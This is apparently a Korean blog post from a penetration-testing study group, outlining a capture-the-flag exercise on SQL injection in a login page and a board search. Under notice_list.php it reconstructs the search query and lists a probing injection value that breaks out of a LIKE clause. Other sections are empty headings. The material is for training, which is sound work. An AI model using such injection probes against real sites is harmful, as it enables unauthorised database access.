---
layout: post
comments: true

title: "SQL Injection CTF 풀이: 로그인과 게시판 분석"
excerpt: "모의해킹 취업반 스터디 7기 8주차"

date: 2024-12-09
last_modified_at:

categories: [ctf]
tags: [web]
redirect_from:
  - /CTF-SQL-Injection-7/
guid: https://s3mper.github.io/CTF-SQL-Injection-7/
---

# login.php
# mypage.php
# notice_list.php
## request
1. option_val: username, title, content
2. board_result: var
select col from table
where '1' = '1' and 'content' like '%board_result%'

a%' and '1%' = '1
option_val=title
board_result=
board_search=%F0%9F%94%8D
date_from=
date_to=

<div class="obsidian-links" style="display: none;">

[\[SECURITY\] SQL Injection 정리](../../_posts/SECURITY/security-fundamentals/2024-11-14-sql-injection.md)

</div>
